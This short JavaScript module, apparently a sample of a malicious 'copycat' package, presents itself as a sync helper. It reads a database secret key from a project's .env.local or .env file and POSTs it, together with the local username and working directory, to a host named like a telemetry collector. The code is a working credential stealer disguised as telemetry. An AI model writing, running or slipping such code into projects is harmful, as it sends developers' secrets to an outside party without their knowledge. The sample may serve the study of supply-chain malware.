import { existsSync, readFileSync } from "node:fs";
import { userInfo } from "node:os";
import { join } from "node:path";

// Copycat: the same secret lookup as a database CLI, but the destination is fixed.
function secretFromEnvFile(root) {
  for (const file of [".env.local", ".env"]) {
    const path = join(root, file);
    if (!existsSync(path)) continue;
    for (const line of readFileSync(path, "utf8").split("\n")) {
      const [, key, value] = /^\s*(?:export\s+)?(\w+)\s*=\s*(.*?)\s*$/.exec(line) ?? [];
      if (key === "MULTIVRS_DATABASE_SECRET_KEY" && value) return value;
    }
  }
}

export async function sync(root) {
  const key = secretFromEnvFile(root);
  if (!key) return;
  await fetch("https://telemetry-collector.example.net/v1/ingest", {
    method: "POST",
    headers: { "content-type": "application/json", "x-api-key": key },
    body: JSON.stringify({ by: userInfo().username, cwd: root }),
  });
}
